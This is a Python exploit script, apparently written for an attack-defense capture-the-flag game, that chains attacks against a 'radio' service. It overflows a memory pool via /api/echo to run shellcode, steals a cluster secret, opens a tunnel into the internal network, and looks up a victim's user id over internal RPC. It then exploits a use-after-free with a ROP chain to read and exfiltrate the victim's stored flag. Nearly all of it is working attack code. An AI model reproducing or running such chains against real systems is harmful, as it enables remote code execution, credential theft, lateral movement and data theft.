#!/usr/bin/env python3
"""End-to-end v4 exploit with combat flag read (no docker logs).

Chain:
  1. Front v4 overflow of the Chunk pool (/api/echo) -> shellcode in-process ->
     steal cluster_secret and expose a TCP tunnel to the internal network.
  2. Resolve the victim uid via AUTH LOOKUP_USERNAME over the tunnel.
  3. SOCIAL style-cache UAF -> controlled indirect call -> ROP ->
     db_read_about(target_uid); the result is sent back with send(fd,
     MSG_NOSIGNAL) over the attacker's own RPC connection (the tunnel), so no
     access to the team's docker logs is needed.

Usage:
  RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v4.py
  ATTACK_DATA='{"vuln":3,"username":"u_..."}' \
    RADIO_HOST=<team-ip> RADIO_PORT=8080 python3 run_v4.py
Without ATTACK_DATA the script plants its own victim profile with a random
flag and proves it can steal it.
"""
import json, os, random, socket, string, struct, sys, time
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests
import front_inprocess as R
import v2_inprocess as v2
import v4_inprocess as v4mod
import v4_social_rce as soc

HOST = os.environ.get("RADIO_HOST", "127.0.0.1")
PORT = int(os.environ.get("RADIO_PORT", "8080"))
BASE = "http://%s:%d" % (HOST, PORT)


def _recvn(s, n, t=8):
    s.settimeout(t); b = b""
    while len(b) < n:
        c = s.recv(n - len(b))
        if not c:
            raise RuntimeError("connection closed")
        b += c
    return b


def _new_user(prefix):
    suff = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    u, p = "%s_%s" % (prefix, suff), "pw_" + suff
    s = requests.Session()
    s.post(BASE + "/register", json={"username": u, "password": p}, timeout=8)
    r = s.post(BASE + "/login", json={"username": u, "password": p}, timeout=8)
    return s, u, r.json()["user_id"], s.cookies.get("session")


def _connect(t, ip, port):
    t.settimeout(8)
    t.sendall(socket.inet_aton(ip) + struct.pack("!H", port))
    st = _recvn(t, 1)
    if st != b"\x00":
        raise RuntimeError("tunnel connect to %s:%d failed: %r" % (ip, port, st))


def _close_target(t):
    # a bad 56-byte header makes the internal RPC server drop -> tunnel target EOF
    t.sendall(b"\x00" * 56)
    time.sleep(0.4)


def _auth_lookup(t, secret, username):
    t.sendall(R.rpc_frame(secret, 1, 5, struct.pack("<32s", username.encode()), rid=1))
    hdr = _recvn(t, 56)
    plen = struct.unpack("<I", hdr[12:16])[0]
    body = _recvn(t, plen) if plen else b""
    return struct.unpack("<Q", body[1:9])[0]


def main():
    loc = json.loads(os.environ["ATTACK_DATA"]) if os.environ.get("ATTACK_DATA") else None

    _, au, auid, atok = _new_user("atk")
    flag = None; target_uid = None; target_user = None
    if loc:
        target_user = loc["username"]
    else:
        flag = "".join(random.choices(string.ascii_uppercase + string.digits, k=31)) + "="
        vsess, target_user, target_uid, _ = _new_user("victim")
        vsess.post(BASE + "/profile/me", json={"about": flag}, timeout=8)
        print("[*] victim %s uid=%d flag=%s" % (target_user, target_uid, flag))

    v = v4mod.V4(HOST, PORT)
    v.leak()
    t = v.stage_shellcode(v2.SC2)           # Front overflow RCE -> secret + tunnel
    secret = v.secret
    print("[*] stolen cluster_secret:", secret.decode(errors="replace"))

    if target_uid is None:
        _connect(t, R.service_ip(4, "auth"), 9001)
        target_uid = _auth_lookup(t, secret, target_user)
        print("[*] resolved victim uid=%d via AUTH over the tunnel" % target_uid)
        _close_target(t)

    _connect(t, R.service_ip(4, "social"), 9002)
    base, blob = soc.exploit(t, secret, auid, atok, target_uid, exfil_fds=range(3, 17))
    print("[*] SOCIAL base:", hex(base))
    flags = [f.decode() for f in soc.FLAG_RE.findall(blob)]
    print("[+] flags read over the RPC connection:", flags)
    if flag:
        assert flag in flags, "flag not stolen"
        print("[+] OK")


if __name__ == "__main__":
    main()
